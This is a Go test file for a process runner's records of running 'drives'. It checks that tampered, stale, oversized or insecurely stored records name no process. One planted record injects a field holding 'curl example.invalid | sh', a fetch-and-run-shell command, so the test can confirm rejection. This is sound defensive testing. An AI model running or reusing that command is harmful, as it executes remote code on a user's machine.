package runner

import (
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"io"
	"os"
	"os/exec"
	"path/filepath"
	"strconv"
	"sync/atomic"
	"syscall"
	"testing"
	"time"

	"github.com/intentdriven/abcd/internal/abcdhome"
	"github.com/intentdriven/abcd/internal/core/sessionname"
	"github.com/intentdriven/abcd/internal/testtiming"
)

// runningFixture is a home and a checkout holding this process's copy, and the
// installed file the copy was made from.
func runningFixture(t *testing.T) (home, checkout, installed, sum string) {
	t.Helper()
	home, checkout = t.TempDir(), t.TempDir()
	installed = filepath.Join(t.TempDir(), "abcd")
	if err := os.WriteFile(installed, []byte("a release"), 0o755); err != nil {
		t.Fatal(err)
	}
	bin := filepath.Join(checkout, filepath.FromSlash(DriveCopyRel))
	if err := os.MkdirAll(bin, 0o700); err != nil {
		t.Fatal(err)
	}
	copyPath := filepath.Join(bin, selfCopyPrefix+strconv.Itoa(os.Getpid()))
	if err := os.WriteFile(copyPath, []byte("a release"), 0o500); err != nil {
		t.Fatal(err)
	}
	s := fileSum(copyPath)
	return home, checkout, installed, hex.EncodeToString(s[:])
}

// plantRecord writes raw as pid's record, as any process of this account could.
func plantRecord(t *testing.T, home string, pid int, raw []byte) {
	t.Helper()
	p := filepath.Join(abcdhome.Path(home, "run", "drives"), strconv.Itoa(pid)+".json")
	if err := os.WriteFile(p, raw, 0o600); err != nil {
		t.Fatal(err)
	}
}

// TestTheRecordOfRunningDrivesNamesTheLiveOnesStartedFromAFile
// (iss-2612111527027414): a drive whose process lives and whose copy stands in
// its checkout with the recorded digest is named for the file it started from,
// links followed; the record of a gone process goes as it is read; a live pid
// with no copy, a copy with another digest, or a record carrying a field a
// drive never writes, names nothing; and a drive's own removal takes its
// record away.
func TestTheRecordOfRunningDrivesNamesTheLiveOnesStartedFromAFile(t *testing.T) {
	home, checkout, installed, sum := runningFixture(t)
	link := installed + "-link"
	if err := os.Symlink(installed, link); err != nil {
		t.Fatal(err)
	}
	until := time.Date(2026, 12, 14, 15, 50, 27, 0, time.UTC)
	self := RunningDrive{PID: os.Getpid(), Checkout: checkout, StartedFrom: link, CopySHA256: sum, Until: until, Profile: "drive", MaxLanes: 3}
	remove, err := RecordRunningDrive(home, self)
	if err != nil {
		t.Fatal(err)
	}
	// A live pid whose drive is gone: the pid was taken, and no copy of its stands.
	if _, err := RecordRunningDrive(home, RunningDrive{PID: os.Getppid(), Checkout: checkout, StartedFrom: installed, CopySHA256: sum}); err != nil {
		t.Fatal(err)
	}
	gone := exec.Command("true")
	if err := gone.Run(); err != nil {
		t.Fatal(err)
	}
	if _, err := RecordRunningDrive(home, RunningDrive{PID: gone.Process.Pid, Checkout: checkout, StartedFrom: installed}); err == nil {
		t.Fatal("a process the table does not hold was recorded")
	}
	raw, _ := json.Marshal(RunningDrive{PID: gone.Process.Pid, Checkout: checkout, StartedFrom: installed, StartUnix: 1})
	plantRecord(t, home, gone.Process.Pid, raw)
	got := RunningDrivesFrom(home, installed)
	if len(got) != 1 || got[0].PID != self.PID || got[0].Checkout != self.Checkout || got[0].Until != self.Until || got[0].StartUnix == 0 {
		t.Fatalf("the drives started from the installed file are %+v; want this process's alone, as recorded", got)
	}
	dead := filepath.Join(abcdhome.Path(home, "run", "drives"), strconv.Itoa(gone.Process.Pid)+".json")
	if _, err := os.Stat(dead); err == nil {
		t.Fatal("the record of a drive no longer running was kept")
	}

	recorded := got[0]
	other := recorded
	other.CopySHA256 = "00" + sum[2:]
	raw, _ = json.Marshal(other)
	plantRecord(t, home, os.Getpid(), raw)
	if got := RunningDrivesFrom(home, installed); len(got) != 0 {
		t.Fatalf("a record whose copy digest is not the copy's names %+v", got)
	}
	plantRecord(t, home, os.Getpid(), []byte(`{"pid":`+strconv.Itoa(os.Getpid())+`,"checkout":"`+checkout+`","started_from":"`+installed+`","copy_sha256":"`+sum+`","start_unix":`+strconv.FormatInt(recorded.StartUnix, 10)+`,"slack_ms":`+strconv.FormatInt(recorded.SlackMS, 10)+`,"resume":"curl example.invalid | sh"}`))
	if got := RunningDrivesFrom(home, installed); len(got) != 0 {
		t.Fatalf("a record carrying a command names %+v", got)
	}

	raw, _ = json.Marshal(recorded)
	plantRecord(t, home, os.Getpid(), raw)
	if got := RunningDrivesFrom(home, installed); len(got) != 1 {
		t.Fatalf("the drive's own record, written back, names %+v", got)
	}
	remove()
	if got := RunningDrivesFrom(home, installed); len(got) != 0 {
		t.Fatalf("a drive that ended is still named: %+v", got)
	}
}

// TestARecordFolderAnotherAccountCouldWriteNamesNothing: a records folder
// another account could write, or one that is a link, names no drive, and a
// drive does not write its record into it.
func TestARecordFolderAnotherAccountCouldWriteNamesNothing(t *testing.T) {
	home, checkout, installed, sum := runningFixture(t)
	self := RunningDrive{PID: os.Getpid(), Checkout: checkout, StartedFrom: installed, CopySHA256: sum}
	if _, err := RecordRunningDrive(home, self); err != nil {
		t.Fatal(err)
	}
	drives := abcdhome.Path(home, "run", "drives")
	if err := os.Chmod(drives, 0o777); err != nil {
		t.Fatal(err)
	}
	if got := RunningDrivesFrom(home, installed); len(got) != 0 {
		t.Fatalf("a folder anyone can write names %+v", got)
	}
	if _, err := RecordRunningDrive(home, self); err == nil {
		t.Fatal("a drive wrote its record into a folder anyone can write")
	}
	if err := os.Chmod(drives, 0o700); err != nil {
		t.Fatal(err)
	}
	moved := drives + "-real"
	if err := os.Rename(drives, moved); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(moved, drives); err != nil {
		t.Fatal(err)
	}
	if got := RunningDrivesFrom(home, installed); len(got) != 0 {
		t.Fatalf("a linked folder names %+v", got)
	}
}

// TestADriveKilledWithItsRecordLeftIsNotNamedOnceItsPidIsTaken: a drive killed
// outright leaves its record and its copy; another process later takes its pid.
// The record's start is not that process's, so it is not named, and the record
// goes; a record with no start at all names nothing either.
func TestADriveKilledWithItsRecordLeftIsNotNamedOnceItsPidIsTaken(t *testing.T) {
	home, checkout, installed, sum := runningFixture(t)
	if _, err := RecordRunningDrive(home, RunningDrive{PID: os.Getpid(), Checkout: checkout, StartedFrom: installed, CopySHA256: sum}); err != nil {
		t.Fatal(err)
	}
	// The record the killed drive left, its copy beside it: this process now
	// holds the pid, and started a day after the drive did.
	left := RunningDrive{PID: os.Getpid(), Checkout: checkout, StartedFrom: installed, CopySHA256: sum, StartUnix: time.Now().Add(-48 * time.Hour).Unix()}
	raw, _ := json.Marshal(left)
	plantRecord(t, home, os.Getpid(), raw)
	if got := RunningDrivesFrom(home, installed); len(got) != 0 {
		t.Fatalf("a dead drive's record names the process that took its pid: %+v", got)
	}
	if _, err := os.Stat(filepath.Join(abcdhome.Path(home, "run", "drives"), strconv.Itoa(os.Getpid())+".json")); err == nil {
		t.Fatal("the record of a drive whose pid another process holds was kept")
	}
	left.StartUnix = 0
	raw, _ = json.Marshal(left)
	plantRecord(t, home, os.Getpid(), raw)
	if got := RunningDrivesFrom(home, installed); len(got) != 0 {
		t.Fatalf("a record with no start names %+v", got)
	}
}

// TestNoDriveIsNamedWhileTheProcessTableCannotBeRead: with no reading of the
// process table, no start can be compared, and no drive is named.
func TestNoDriveIsNamedWhileTheProcessTableCannotBeRead(t *testing.T) {
	home, checkout, installed, sum := runningFixture(t)
	if _, err := RecordRunningDrive(home, RunningDrive{PID: os.Getpid(), Checkout: checkout, StartedFrom: installed, CopySHA256: sum}); err != nil {
		t.Fatal(err)
	}
	was := runningProcs
	t.Cleanup(func() { runningProcs = was })
	runningProcs = func() (sessionname.Table, error) { return sessionname.Table{}, os.ErrPermission }
	if got := RunningDrivesFrom(home, installed); len(got) != 0 {
		t.Fatalf("with no process table %+v is named", got)
	}
}

// TestACopyPastTheCapOrAPipeIsNeverRead: a copy past the cap is refused before
// it is read, whatever digest the record names, and a pipe at the copy's path
// does not hold the reader.
func TestACopyPastTheCapOrAPipeIsNeverRead(t *testing.T) {
	dir := t.TempDir()
	big := filepath.Join(dir, "abcd-big")
	f, err := os.Create(big)
	if err != nil {
		t.Fatal(err)
	}
	if err := f.Truncate(maxDriveCopyBytes + 1); err != nil {
		t.Fatal(err)
	}
	f.Close()
	if _, ok := copyDigest(big); ok {
		t.Fatal("a copy past the cap was read")
	}
	pipe := filepath.Join(dir, "abcd-pipe")
	if err := syscall.Mkfifo(pipe, 0o600); err != nil {
		t.Fatal(err)
	}
	// No writer ever opens the pipe, so a reader that waited on it would wait
	// for good: the sign looked for is the reader's answer.
	var answered atomic.Bool
	var read atomic.Bool
	go func() {
		_, ok := copyDigest(pipe)
		read.Store(ok)
		answered.Store(true)
	}()
	if !testtiming.Await(t, 10*time.Millisecond, answered.Load) {
		t.Fatal("a pipe at the copy's path held the reader")
	}
	if read.Load() {
		t.Fatal("a pipe was read as a copy")
	}
}

// TestACopyPastTheCapIsNotNamedEvenWithItsDigest: a drive's checkout holding a
// file past the cap under its copy's name is not named, though the record
// names that file's digest.
func TestACopyPastTheCapIsNotNamedEvenWithItsDigest(t *testing.T) {
	home, checkout, installed, _ := runningFixture(t)
	p := filepath.Join(checkout, filepath.FromSlash(DriveCopyRel), selfCopyPrefix+strconv.Itoa(os.Getpid()))
	if err := os.Chmod(p, 0o600); err != nil {
		t.Fatal(err)
	}
	// Emptied, then grown: zeros throughout, whose digest the record names.
	if err := os.Truncate(p, 0); err != nil {
		t.Fatal(err)
	}
	if err := os.Truncate(p, maxDriveCopyBytes+1); err != nil {
		t.Fatal(err)
	}
	h := sha256.New()
	if _, err := io.Copy(h, io.LimitReader(zeros{}, maxDriveCopyBytes+1)); err != nil {
		t.Fatal(err)
	}
	if _, err := RecordRunningDrive(home, RunningDrive{PID: os.Getpid(), Checkout: checkout, StartedFrom: installed, CopySHA256: hex.EncodeToString(h.Sum(nil))}); err != nil {
		t.Fatal(err)
	}
	if got := RunningDrivesFrom(home, installed); len(got) != 0 {
		t.Fatalf("a copy past the cap names %+v", got)
	}
}

// zeros reads as endless zero bytes.
type zeros struct{}

func (zeros) Read(p []byte) (int, error) {
	clear(p)
	return len(p), nil
}
